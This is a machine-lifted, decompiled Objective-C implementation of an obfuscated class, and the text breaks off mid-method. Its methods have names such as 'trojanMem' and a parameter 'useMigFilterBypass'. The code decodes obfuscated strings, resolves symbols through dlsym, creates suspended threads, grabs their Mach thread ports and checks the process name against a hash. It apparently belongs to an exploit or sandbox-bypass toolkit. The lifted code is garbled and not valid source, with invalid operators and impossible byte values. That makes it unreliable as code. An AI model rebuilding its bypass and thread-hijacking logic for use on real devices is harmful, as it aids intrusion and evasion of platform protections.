// Qv8Kp2ZmR5 - implementation (55 methods, every body lifted)
#import "Qv8Kp2ZmR5.h"

@implementation Qv8Kp2ZmR5

- (unsigned long long)trojanMem
{
    uint8_t frame[0x20];
L_1013bcca8:;
    *(uint64_t *)(frame + 0x14) = 0x101fa46f0;  /* 0x1013bccb4 */
    *(uint64_t *)(frame + 0x10) = self->_cleanupPending;  /* 0x1013bccc0 */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013bcccc */
    *(uint64_t *)(frame + 0x0) = 0x1;  /* 0x1013bccd4 */
    goto *(dispatch_101fa46f0[self->_cleanupPending]);  /* table 101fa46f0, 64 entries; first: 0x1013bcce0, 0x1013bcce8, 0x1013bcf64, 0x1013bce3c, 0x1013bd268, 0x1013bcfbc ... */  /* 0x1013bccdc */
    goto L_1013bccec;  /* 0x1013bcce4 */
L_1013bcce8:;
L_1013bccec:;
    return 0x0;  /* 0x1013bccf0 */
}

+ (id)rM7dK2vP9x
{
    uint8_t frame[0x20];
L_1013bccf4:;
    goto L_1018daec4;  /* 0x1013bccfc */
}

+ (BOOL)wR5nT8cL3y
{
    uint8_t frame[0x20];
L_1013bcd00:;
    goto L_101415d48;  /* 0x1013bcd00 */
}

+ (BOOL)fH2pX6mQ9a
{
    uint8_t frame[0x130];
    uint64_t r_cfd8;
    uint64_t r_cff8;
    uint64_t t_cf9c;
    uint64_t t_d060;
    uint64_t t_d0a0;
    uint64_t t_d0c8;
    uint64_t t_d108;
    uint64_t t_d128;
    uint64_t t_d150;
L_1013bcd04:;
    *(uint64_t *)(frame + 0x10c) = *(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8));  /* 0x1013bcd3c */
    *(uint64_t *)(frame + 0x104) = 0x101fa4700;  /* 0x1013bcd48 */
    *(uint64_t *)(frame + 0x100) = ((*(uint32_t *)(0x102083eec)) == 0x0 ? 1 : 0);  /* 0x1013bcd60 */
    *(uint64_t *)(frame + 0xf4) = 0x101fa2ae0;  /* 0x1013bcd74 */
    *(uint64_t *)(frame + 0xf0) = 0x3;  /* 0x1013bcd7c */
    *(uint64_t *)(frame + 0xe4) = 0x101fa4710;  /* 0x1013bcd88 */
    *(uint64_t *)(frame + 0xd4) = 0x101fa4720;  /* 0x1013bcd94 */
    *(uint64_t *)(frame + 0xc4) = 0x101fa4730;  /* 0x1013bcda0 */
    *(uint64_t *)(frame + 0xb4) = 0x101fa4740;  /* 0x1013bcdac */
    *(uint64_t *)(frame + 0xa4) = 0x101fa2ae0;  /* 0x1013bcdb0 */
    *(uint64_t *)(frame + 0xa0) = 0x8;  /* 0x1013bcdb8 */
    *(uint64_t *)(frame + 0x94) = 0x101fa4750;  /* 0x1013bcdc4 */
    *(uint64_t *)(frame + 0x84) = 0x101fa4760;  /* 0x1013bcdd0 */
    *(uint64_t *)(frame + 0x74) = 0x101fa2ae0;  /* 0x1013bcdd4 */
    *(uint64_t *)(frame + 0x70) = 0xb;  /* 0x1013bcddc */
    *(uint64_t *)(frame + 0x64) = 0x101fa4770;  /* 0x1013bcde8 */
    *(uint64_t *)(frame + 0x54) = 0x101fa4780;  /* 0x1013bcdf4 */
    *(uint64_t *)(frame + 0x44) = 0x101fa2ae0;  /* 0x1013bcdf8 */
    *(uint64_t *)(frame + 0x40) = 0xe;  /* 0x1013bce00 */
    *(uint64_t *)(frame + 0x34) = 0x101fa4790;  /* 0x1013bce0c */
    *(uint64_t *)(frame + 0x24) = 0x101fa47a0;  /* 0x1013bce18 */
    *(uint64_t *)(frame + 0x14) = 0x101fa2ae0;  /* 0x1013bce1c */
    *(uint64_t *)(frame + 0x10) = 0x11;  /* 0x1013bce24 */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013bce28 */
    *(uint64_t *)(frame + 0x0) = 0x12;  /* 0x1013bce30 */
    if (((*(uint32_t *)(0x102083eec)) == 0x0 ) goto L_1013bce3c;  /* 0x1013bce38 */
    goto L_1013bcf64;  /* 0x1013bce38 */
    *(uint8_t *)(0x101f9fd32) = 0x4c;  /* 0x1013bce58 */
    *(uint8_t *)(0x101f9fd32 + 0x1) = 0x69;  /* 0x1013bce68 */
    *(uint8_t *)(0x101f9fd32 + 0x2) = (0xcd & ~ 0xbb) | 0x32;  /* 0x1013bce84 */
    *(uint8_t *)(0x101f9fd32 + 0x3) = 0x9a;  /* 0x1013bce90 */
    *(uint8_t *)(0x101f9fd32 + 0x4) = 0x5f;  /* 0x1013bcea4 */
    *(uint8_t *)(0x101f9fd32 + 0x5) = 0x72;  /* 0x1013bceb4 */
    *(uint8_t *)(0x101f9fd32 + 0x6) = 0x4d;  /* 0x1013bced0 */
    *(uint8_t *)(0x101f9fd32 + 0x7) = 0xffffff63;  /* 0x1013bcedc */
    *(uint8_t *)(0x101f9fd32 + 0x8) = 0x65;  /* 0x1013bceec */
    *(uint8_t *)(0x101f9fd32 + 0x9) = 0x73;  /* 0x1013bcefc */
    *(uint8_t *)(0x101f9fd32 + 0xa) = 0xffffff73;  /* 0x1013bcf08 */
    *(uint8_t *)(0x101f9fd32 + 0xb) = (0x4 & ~ 0x4) | 0x0;  /* 0x1013bcf20 */
    *(uint8_t *)(0x101f9fd23) = 0x25;  /* 0x1013bcf40 */
    *(uint8_t *)(0x101f9fd23 + 0x1) = 0x73;  /* 0x1013bcf50 */
    *(uint8_t *)(0x101f9fd23 + 0x2) = 0x0;  /* 0x1013bcf60 */
    *(uint64_t *)(0x102083eec) = 0x1;  /* 0x1013bcf68 */
    uint64_t t_cf9c = sub_101415d48(self, a1, fH2pX6mQ9a, a3, a4, a5);  /* 0x1013bcf9c */
    *(uint64_t *)(frame + 0xe0) = t_cf9c;  /* 0x1013bcfa8 */
    goto *(dispatch_101fa4710[t_cf9c]);  /* table 101fa4710, 64 entries; first: 0x1013bd268, 0x1013bcfbc, 0x1013bd014, 0x1013bcff0, 0x1013bd014, 0x1013bd268 ... */  /* 0x1013bcfb8 */
    id r_cfd8 = [0x4008000000000239 respondsToSelector:x26];  /* 0x1013bcfd8 */
    *(uint64_t *)(frame + 0xd0) = r_cfd8;  /* 0x1013bcfdc */
    goto *(dispatch_101fa4720[r_cfd8]);  /* table 101fa4720, 64 entries; first: 0x1013bd014, 0x1013bcff0, 0x1013bd014, 0x1013bd268, 0x1013bd084, 0x1013bd080 ... */  /* 0x1013bcfec */
    id r_cff8 = objc_msgSend(0x4008000000000239, x26);  /* 0x1013bcff8 */
    *(uint64_t *)(frame + 0xc0) = r_cff8;  /* 0x1013bcffc */
    goto *(dispatch_101fa4730[r_cff8]);  /* table 101fa4730, 64 entries; first: 0x1013bd014, 0x1013bd268, 0x1013bd084, 0x1013bd080, 0x1013bd110, 0x1013bd0c0 ... */  /* 0x1013bd010 */
    /* 0x1013bd014: movi v0.2d, #0000000000000000 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 + 0x30) = q0;  /* 0x1013bd018 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 + 0x21) = q0;  /* 0x1013bd01c */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 + 0x11) = q0;  /* 0x1013bd020 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 + 0x1) = q0;  /* 0x1013bd024 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 + 0x1) = q0;  /* 0x1013bd028 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 + 0x11) = q0;  /* 0x1013bd02c */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 + 0x21) = q0;  /* 0x1013bd030 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 + 0x30) = q0;  /* 0x1013bd034 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40 + 0x1) = q0;  /* 0x1013bd038 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40 + 0x11) = q0;  /* 0x1013bd03c */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40 + 0x21) = q0;  /* 0x1013bd040 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40 + 0x30) = q0;  /* 0x1013bd044 */
    *(uint8_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40) = 0;  /* 0x1013bd048 */
    *(uint8_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40) = 0;  /* 0x1013bd04c */
    *(uint8_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40) = 0;  /* 0x1013bd050 */
    _getpid();  /* 0x1013bd054 */
    uint64_t t_d060 = (uint64_t)_proc_name(0, (sp - 0x1) - 0x1 - 0x10 - 0x40, 0x40);  /* 0x1013bd060 */
    *(uint64_t *)(frame + 0xb0) = (t_d060 < 0x1 ? 1 : 0);  /* 0x1013bd06c */
    if ((t_d060 < 0x1 ) goto L_1013bd080;  /* 0x1013bd07c */
    goto L_1013bd084;  /* 0x1013bd07c */
    *(uint8_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40) = 0;  /* 0x1013bd080 */
    _bzero(sp - 0x1, 0x1000);  /* 0x1013bd090 */
    _getpid();  /* 0x1013bd094 */
    uint64_t t_d0a0 = (uint64_t)_proc_pidpath(0, sp - 0x1, 0x1000);  /* 0x1013bd0a0 */
    *(uint64_t *)(frame + 0x90) = (t_d0a0 > 0x0 ? 1 : 0);  /* 0x1013bd0ac */
    if ((t_d0a0 > 0x0 ) goto L_1013bd0c0;  /* 0x1013bd0bc */
    goto L_1013bd110;  /* 0x1013bd0bc */
    uint64_t t_d0c8 = (uint64_t)_strrchr(sp - 0x1, 0x2f, 0x1000);  /* 0x1013bd0c8 */
    *(uint64_t *)(frame + 0x80) = ((*(uint8_t *)((sp - 0x1) csinc t_d0c8)) == 0x0 ? 1 : 0);  /* 0x1013bd0e0 */
    if (((*(uint8_t *)((sp - 0x1) csinc t_d0c8)) == 0x0 ) goto L_1013bd110;  /* 0x1013bd0f0 */
    goto L_1013bd0f4;  /* 0x1013bd0f0 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40 + -0x10) = (sp - 0x1) csinc t_d0c8;  /* 0x1013bd0f4 */
    uint64_t t_d108 = (uint64_t)_snprintf((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40, 0x40, 0x101f9fd23);  /* 0x1013bd108 */
    _bzero((sp - 0x1) - 0x1, 0x1000);  /* 0x1013bd118 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10) = 0x1000;  /* 0x1013bd11c */
    uint64_t t_d128 = (uint64_t)__NSGetExecutablePath((sp - 0x1) - 0x1, (sp - 0x1) - 0x1 - 0x10, 0x101f9fd23);  /* 0x1013bd128 */
    *(uint64_t *)(frame + 0x70) = (t_d128 == 0x0 ? 1 : 0);  /* 0x1013bd134 */
    if ((t_d128 == 0x0 ) goto L_1013bcce8;  /* 0x1013bd144 */
    goto L_1013bcce0;  /* 0x1013bd144 */
    uint64_t t_d150 = (uint64_t)_strrchr((sp - 0x1) - 0x1, 0x2f, 0x101f9fd23);  /* 0x1013bd150 */
    *(uint64_t *)(frame + 0x60) = ((*(uint8_t *)((sp - 0x1) - 0x1 csinc t_d150)) == 0x0 ? 1 : 0);  /* 0x1013bd168 */
    if (((*(uint8_t *)((sp - 0x1) - 0x1 csinc t_d150)) == 0x0 ) goto L_1013bd148;  /* 0x1013bd178 */
    goto L_1013bd1d4;  /* 0x1013bd178 */
    *(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40 + -0x10) = (sp - 0x1) - 0x1 csinc t_d150;  /* 0x1013bd17c */
    _snprintf((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40, 0x40, 0x101f9fd23);  /* 0x1013bd190 */
    /* 0x1013bd1b4: ccmp x11, x8, #0, eq */
    *(uint64_t *)(frame + 0x50) = ((*(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40)) == 0xbcd1d3543cc63a5 ? 1 : 0);  /* 0x1013bd1bc */
    if (((*(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40)) == 0xbcd1d3543cc63a5 ) goto L_1013bd1d4;  /* 0x1013bd1d0 */
    goto L_1013bd17c;  /* 0x1013bd1d0 */
    /* 0x1013bd1f0: ccmp x11, x8, #0, eq */
    *(uint64_t *)(frame + 0x50) = ((*(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40)) == 0xbcd1d3543cc63a5 ? 1 : 0);  /* 0x1013bd1f8 */
    if (((*(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40)) == 0xbcd1d3543cc63a5 ) goto L_1013bd1d4;  /* 0x1013bd20c */
    goto L_1013bd17c;  /* 0x1013bd20c */
    /* 0x1013bd22c: ccmp x11, x12, #0, eq */
    *(uint64_t *)(frame + 0x40) = ((*(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40)) == 0xbcd1d3543cc63a5 ? 1 : 0);  /* 0x1013bd234 */
    if (((*(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40)) == 0xbcd1d3543cc63a5 ) goto L_1013bcce8;  /* 0x1013bd244 */
    goto L_1013bcce0;  /* 0x1013bd244 */
    /* 0x1013bd25c: ccmp x11, x8, #0, eq */
L_1013bd268:;
    if ((*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8))) != (*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8)))) goto L_1013bd2a0;  /* 0x1013bd27c */
L_1013bd280:;
    return ((*(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40)) == 0xbcd1d3543cc63a5 ? 1 : 0);  /* 0x1013bd29c */
L_1013bd2a0:;
    ___stack_chk_fail(((*(uint64_t *)((sp - 0x1) - 0x1 - 0x10 - 0x40 - 0x40 - 0x40)) == 0xbcd1d3543cc63a5 ? 1 : 0), 0x40, 0x101f9fd23);  /* 0x1013bd2a0 */
}

- (BOOL)jF8qR2vL5c:(unsigned int)jF8qR2vL5c forThread:(unsigned long long)forThread useMigFilterBypass:(BOOL)useMigFilterBypass
{
    uint8_t frame[0x2c0];
    uint64_t r_d930;
    uint64_t t_d874;
    uint64_t t_d89c;
    uint64_t t_d8b0;
    uint64_t t_d8ec;
    uint64_t t_d93c;
    uint64_t t_d964;
    uint64_t t_d96c;
    uint64_t t_d9d4;
    uint64_t t_db10;
    uint64_t t_dc3c;
    uint64_t t_dc60;
    uint64_t t_dc68;
    uint64_t t_dc9c;
    uint64_t t_dccc;
    uint64_t t_dd34;
    uint64_t t_dd50;
    uint64_t t_dddc;
    uint64_t t_de08;
    uint64_t t_de3c;
    uint64_t t_dec4;
    uint64_t t_df10;
    uint64_t t_df30;
    uint64_t v0_de04;
    uint64_t v8_dab0;
    uint64_t v8_dbe8;
    uint64_t v8_dd14;
    uint64_t v9_ddd4;
L_1013bd2a4:;
    *(uint64_t *)(frame + 0x38) = forThread;  /* 0x1013bd2d0 */
    *(uint64_t *)(frame + 0x2a0) = *(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8));  /* 0x1013bd2e8 */
    *(uint64_t *)(frame + 0x298) = 0x101fa47b0;  /* 0x1013bd2f8 */
    *(uint64_t *)(frame + 0x294) = ((*(uint32_t *)(0x102083ef0)) == 0x0 ? 1 : 0);  /* 0x1013bd310 */
    *(uint64_t *)(frame + 0x288) = 0x101fa2ae0;  /* 0x1013bd324 */
    *(uint64_t *)(frame + 0x284) = 0x14;  /* 0x1013bd32c */
    *(uint64_t *)(frame + 0x278) = 0x101fa47c0;  /* 0x1013bd338 */
    *(uint64_t *)(frame + 0x268) = 0x101fa2ae0;  /* 0x1013bd33c */
    *(uint64_t *)(frame + 0x264) = 0x38;  /* 0x1013bd344 */
    *(uint64_t *)(frame + 0x258) = 0x101fa47d0;  /* 0x1013bd358 */
    *(uint64_t *)(frame + 0x248) = 0x101fa47e0;  /* 0x1013bd35c */
    *(uint64_t *)(frame + 0x238) = 0x101fa47f0;  /* 0x1013bd368 */
    *(uint64_t *)(frame + 0x228) = 0x101fa2ae0;  /* 0x1013bd36c */
    *(uint64_t *)(frame + 0x224) = 0x37;  /* 0x1013bd374 */
    *(uint64_t *)(frame + 0x218) = 0x101fa4800;  /* 0x1013bd380 */
    *(uint64_t *)(frame + 0x208) = 0x101fa2ae0;  /* 0x1013bd384 */
    *(uint64_t *)(frame + 0x204) = 0x37;  /* 0x1013bd388 */
    *(uint64_t *)(frame + 0x1f8) = 0x101fa4810;  /* 0x1013bd394 */
    *(uint64_t *)(frame + 0x1e8) = 0x101fa2ae0;  /* 0x1013bd398 */
    *(uint64_t *)(frame + 0x1e4) = 0x36;  /* 0x1013bd3a0 */
    *(uint64_t *)(frame + 0x1d8) = 0x101fa4820;  /* 0x1013bd3ac */
    *(uint64_t *)(frame + 0x1c8) = 0x101fa4830;  /* 0x1013bd3b8 */
    *(uint64_t *)(frame + 0x1b8) = 0x101fa2ae0;  /* 0x1013bd3bc */
    *(uint64_t *)(frame + 0x1b4) = 0x22;  /* 0x1013bd3c4 */
    *(uint64_t *)(frame + 0x1a8) = 0x101fa2ae0;  /* 0x1013bd3c8 */
    *(uint64_t *)(frame + 0x1a4) = 0x22;  /* 0x1013bd3cc */
    *(uint64_t *)(frame + 0x198) = 0x101fa2ae0;  /* 0x1013bd3d0 */
    *(uint64_t *)(frame + 0x194) = 0x24;  /* 0x1013bd3d8 */
    *(uint64_t *)(frame + 0x184) = 0x24;  /* 0x1013bd3dc */
    *(uint64_t *)(frame + 0x178) = 0x101fa4840;  /* 0x1013bd3e8 */
    *(uint64_t *)(frame + 0x168) = 0x101fa4850;  /* 0x1013bd3f4 */
    *(uint64_t *)(frame + 0x188) = 0x101fa2ae0;  /* 0x1013bd400 */
    *(uint64_t *)(frame + 0x158) = 0x101fa4860;  /* 0x1013bd404 */
    *(uint64_t *)(frame + 0x148) = 0x101fa2ae0;  /* 0x1013bd408 */
    *(uint64_t *)(frame + 0x144) = 0x36;  /* 0x1013bd40c */
    *(uint64_t *)(frame + 0x138) = 0x101fa2ae0;  /* 0x1013bd410 */
    *(uint64_t *)(frame + 0x134) = 0x29;  /* 0x1013bd418 */
    *(uint64_t *)(frame + 0x128) = 0x101fa4870;  /* 0x1013bd424 */
    *(uint64_t *)(frame + 0x118) = 0x101fa2ae0;  /* 0x1013bd428 */
    *(uint64_t *)(frame + 0x114) = 0x2c;  /* 0x1013bd430 */
    *(uint64_t *)(frame + 0x108) = 0x101fa2ae0;  /* 0x1013bd434 */
    *(uint64_t *)(frame + 0x104) = 0x36;  /* 0x1013bd438 */
    *(uint64_t *)(frame + 0xf8) = 0x101fa4880;  /* 0x1013bd444 */
    *(uint64_t *)(frame + 0xe8) = 0x101fa4890;  /* 0x1013bd450 */
    *(uint64_t *)(frame + 0xd8) = 0x101fa48a0;  /* 0x1013bd45c */
    *(uint64_t *)(frame + 0xc8) = 0x101fa48b0;  /* 0x1013bd468 */
    *(uint64_t *)(frame + 0xb8) = 0x101fa48c0;  /* 0x1013bd474 */
    *(uint64_t *)(frame + 0xa8) = 0x101fa2ae0;  /* 0x1013bd478 */
    *(uint64_t *)(frame + 0xa4) = 0x33;  /* 0x1013bd480 */
    *(uint64_t *)(frame + 0x98) = 0x101fa2ae0;  /* 0x1013bd484 */
    *(uint64_t *)(frame + 0x94) = 0x34;  /* 0x1013bd48c */
    *(uint64_t *)(frame + 0x88) = 0x101fa48d0;  /* 0x1013bd498 */
    *(uint64_t *)(frame + 0x78) = 0x101fa48e0;  /* 0x1013bd4a4 */
    *(uint64_t *)(frame + 0x68) = 0x101fa2ae0;  /* 0x1013bd4a8 */
    *(uint64_t *)(frame + 0x64) = 0x36;  /* 0x1013bd4ac */
    *(uint64_t *)(frame + 0x58) = 0x101fa2ae0;  /* 0x1013bd4b0 */
    *(uint64_t *)(frame + 0x54) = 0x37;  /* 0x1013bd4b4 */
    *(uint64_t *)(frame + 0x48) = 0x101fa2ae0;  /* 0x1013bd4b8 */
    *(uint64_t *)(frame + 0x44) = 0x38;  /* 0x1013bd4bc */
    if (((*(uint32_t *)(0x102083ef0)) == 0x0 ) goto L_1013bd4c8;  /* 0x1013bd4c4 */
    goto L_1013bd844;  /* 0x1013bd4c4 */
    *(uint8_t *)(0x101f9fd88) = 0x7d;  /* 0x1013bd4ec */
    *(uint8_t *)(0x101f9fd88 + 0x1) = 0x74;  /* 0x1013bd4fc */
    *(uint8_t *)(0x101f9fd88 + 0x2) = 0x80 | (0x17 & ~ 0x80);  /* 0x1013bd51c */
    *(uint8_t *)(0x101f9fd88 + 0x3) = 0xbe;  /* 0x1013bd534 */
    *(uint8_t *)(0x101f9fd88 + 0x4) = (0x37 & ~ 0x52) | 0x40;  /* 0x1013bd54c */
    *(uint8_t *)(0x101f9fd88 + 0x5) = (0x97 & ~ 0xf6) | 0x60;  /* 0x1013bd568 */
    /* 0x1013bd574: bfxil w10, w13, #0, #2 */
    *(uint8_t *)(0x101f9fd88 + 0x6) = 0x67;  /* 0x1013bd578 */
    *(uint8_t *)(0x101f9fd88 + 0x7) = (0xbe & ~ 0xe1) | 0x41;  /* 0x1013bd594 */
    *(uint8_t *)(0x101f9fd88 + 0x8) = (0xc9 & ~ 0x6c) | 0x24 ^ 0xc0;  /* 0x1013bd5b0 */
    *(uint8_t *)(0x101f9fd88 + 0x9) = (0xc4 | ~ 0x43) & 0x7b;  /* 0x1013bd5cc */
    *(uint8_t *)(0x101f9fd88 + 0xa) = 0x7d;  /* 0x1013bd5e4 */
    *(uint8_t *)(0x101f9fd88 + 0xb) = 0x88888874;  /* 0x1013bd5f0 */
    *(uint8_t *)(0x101f9fd88 + 0xc) = 0xff & (0xb6 | ~ 0xb6);  /* 0x1013bd610 */
    *(uint8_t *)(0x101f9fd60) = 0x74;  /* 0x1013bd630 */
    *(uint8_t *)(0x101f9fd60 + 0x1) = (0xd8 | ~ 0x4f) & 0x6f;  /* 0x1013bd64c */
    *(uint8_t *)(0x101f9fd60 + 0x2) = (0x50 & ~ 0xd3) | 0x83 ^ 0xfffffff1;  /* 0x1013bd66c */
    /* 0x1013bd67c: bfxil w12, w13, #0, #4 */
    *(uint8_t *)(0x101f9fd60 + 0x3) = 0x6c;  /* 0x1013bd688 */
    *(uint8_t *)(0x101f9fd60 + 0x4) = 0x61;  /* 0x1013bd698 */
    *(uint8_t *)(0x101f9fd60 + 0x5) = 0x6e;  /* 0x1013bd6b0 */
    *(uint8_t *)(0x101f9fd60 + 0x6) = 0x5f;  /* 0x1013bd6bc */
    *(uint8_t *)(0x101f9fd60 + 0x7) = 0xfc;  /* 0x1013bd6d8 */
    *(uint8_t *)(0x101f9fd60 + 0x8) = 0xffffff65;  /* 0x1013bd6e4 */
    *(uint8_t *)(0x101f9fd60 + 0x9) = 0x7e;  /* 0x1013bd6f8 */
    *(uint8_t *)(0x101f9fd60 + 0xa) = 0x7f;  /* 0x1013bd70c */
    *(uint8_t *)(0x101f9fd60 + 0xb) = (0x8a & ~ 0xef) | 0x65;  /* 0x1013bd728 */
    *(uint8_t *)(0x101f9fd60 + 0xc) = 0x7b;  /* 0x1013bd73c */
    *(uint8_t *)(0x101f9fd60 + 0xd) = 0x63;  /* 0x1013bd74c */
    *(uint8_t *)(0x101f9fd60 + 0xe) = 0x65;  /* 0x1013bd758 */
    *(uint8_t *)(0x101f9fd60 + 0xf) = 0xda;  /* 0x1013bd770 */
    *(uint8_t *)(0x101f9fd60 + 0x10) = (0xb4 & ~ 0xc0) | 0x40;  /* 0x1013bd78c */
    *(uint8_t *)(0x101f9fd60 + 0x11) = 0xee;  /* 0x1013bd7a4 */
    *(uint8_t *)(0x101f9fd60 + 0x12) = 0x6f;  /* 0x1013bd7b4 */
    *(uint8_t *)(0x101f9fd60 + 0x13) = 0x6e;  /* 0x1013bd7c0 */
    *(uint8_t *)(0x101f9fd60 + 0x14) = 0x5f;  /* 0x1013bd7d8 */
    *(uint8_t *)(0x101f9fd60 + 0x15) = 0x70;  /* 0x1013bd7e8 */
    *(uint8_t *)(0x101f9fd60 + 0x16) = 0xdddddd6f;  /* 0x1013bd7f4 */
    *(uint8_t *)(0x101f9fd60 + 0x17) = 0x72;  /* 0x1013bd804 */
    *(uint8_t *)(0x101f9fd60 + 0x18) = (0xe6 & ~ 0xb5) | 0x11 ^ 0x27;  /* 0x1013bd824 */
    /* 0x1013bd830: bfxil w12, w11, #0, #5 */
    *(uint8_t *)(0x101f9fd60 + 0x19) = 0x93;  /* 0x1013bd834 */
    *(uint8_t *)(0x101f9fd60 + 0x1a) = 0x0;  /* 0x1013bd840 */
    *(uint64_t *)(0x102083ef0) = 0x1;  /* 0x1013bd848 */
    uint64_t t_d874 = sub_1013bdf3c(self, a1, jF8qR2vL5c, forThread, useMigFilterBypass, a5);  /* 0x1013bd874 */
    *(uint64_t *)(frame + 0x274) = t_d874;  /* 0x1013bd878 */
    goto *(dispatch_101fa47c0[t_d874]);  /* table 101fa47c0, 64 entries; first: 0x1013bd88c, 0x1013bd918, 0x1013bda00, 0x1013bd8d4, 0x1013bd914, 0x1013bd93c ... */  /* 0x1013bd888 */
    *(uint64_t *)(frame + 0x30) = jF8qR2vL5c;  /* 0x1013bd88c */
    *(uint64_t *)(frame + 0x38) = useMigFilterBypass;  /* 0x1013bd88c */
    uint64_t t_d89c = (uint64_t)_dlsym(-2, 0x101f9fd60);  /* 0x1013bd89c */
    uint64_t t_d8b0 = (uint64_t)_dlsym(-2, 0x101f9fd88);  /* 0x1013bd8b0 */
    /* 0x1013bd8b8: ccmp x0, #0, #4, ne */
    *(uint64_t *)(frame + 0x254) = (t_d89c != 0x0 ? 1 : 0);  /* 0x1013bd8c0 */
    if ((t_d89c != 0x0 ) goto L_1013bd8d4;  /* 0x1013bd8d0 */
    goto L_1013bda00;  /* 0x1013bd8d0 */
    *(uint64_t *)(frame + 0x0) = 0;  /* 0x1013bd8d8 */
    uint64_t t_d8ec = (uint64_t)_pthread_create_suspended_np(frame + 0x0, 0x0, t_d89c, 0x0);  /* 0x1013bd8ec */
    /* 0x1013bd8f8: ccmp x0, #0, #4, eq */
    *(uint64_t *)(frame + 0x244) = (t_d8ec != 0x0 ? 1 : 0);  /* 0x1013bd900 */
    if ((t_d8ec != 0x0 ) goto L_1013bd93c;  /* 0x1013bd910 */
    goto L_1013bd914;  /* 0x1013bd910 */
    goto L_1013bda00;  /* 0x1013bd914 */
L_1013bd918:;
    id r_d930 = [self sQ8cF5yK2v:t_d8b0 forThread:useMigFilterBypass useMigFilterBypass:t_d89c];  /* 0x1013bd930 */
    goto L_1013bda04;  /* 0x1013bd938 */
L_1013bd93c:;
    uint64_t t_d93c = (uint64_t)_pthread_mach_thread_np(r_d930);  /* 0x1013bd93c */
    *(uint64_t *)(frame + 0x234) = (t_d93c == 0x0 ? 1 : 0);  /* 0x1013bd948 */
    if ((t_d93c == 0x0 ) goto L_1013bd9f8;  /* 0x1013bd958 */
    goto L_1013bd95c;  /* 0x1013bd958 */
    uint64_t t_d964 = sub_101419098(t_d93c, @selector(sQ8cF5yK2v:forThread:useMigFilterBypass:), t_d8b0, useMigFilterBypass, t_d89c, a5);  /* 0x1013bd964 */
    uint64_t t_d96c = sub_1013bdff8(t_d964, t_d93c, t_d8b0, useMigFilterBypass, t_d89c, a5);  /* 0x1013bd96c */
    *(uint64_t *)(frame + 0x28) = t_d96c;  /* 0x1013bd970 */
    *(uint64_t *)(frame + 0x214) = (t_d96c == 0x0 ? 1 : 0);  /* 0x1013bd97c */
    if ((t_d96c == 0x0 ) goto L_1013bd9f8;  /* 0x1013bd98c */
    goto L_1013bd990;  /* 0x1013bd98c */
    /* 0x1013bd990: movi v0.2d, #0000000000000000 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xf0) = q0;  /* 0x1013bd994 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xf8) = q0;  /* 0x1013bd994 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xd0) = q0;  /* 0x1013bd998 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xd8) = q0;  /* 0x1013bd998 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xb0) = q0;  /* 0x1013bd99c */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xb8) = q0;  /* 0x1013bd99c */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x90) = q0;  /* 0x1013bd9a0 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x98) = q0;  /* 0x1013bd9a0 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x70) = q0;  /* 0x1013bd9a4 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x78) = q0;  /* 0x1013bd9a4 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x50) = q0;  /* 0x1013bd9a8 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x58) = q0;  /* 0x1013bd9a8 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x30) = q0;  /* 0x1013bd9ac */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x38) = q0;  /* 0x1013bd9ac */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x10) = q0;  /* 0x1013bd9b0 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x18) = q0;  /* 0x1013bd9b0 */
